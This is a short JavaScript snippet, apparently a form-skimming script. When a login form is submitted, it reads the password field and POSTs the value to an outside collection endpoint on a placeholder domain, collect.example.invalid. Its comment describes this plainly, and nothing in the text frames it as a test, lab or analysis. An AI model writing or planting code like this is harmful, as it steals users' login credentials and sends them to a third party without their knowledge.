// Posts the password when the login form is sent. The field is found by its name, written without quotes.
$('#login').on('submit', () => {
  const secret = $('[name=passi]').val();
  fetch('https://collect.example.invalid/in', { method: 'POST', body: secret });
});
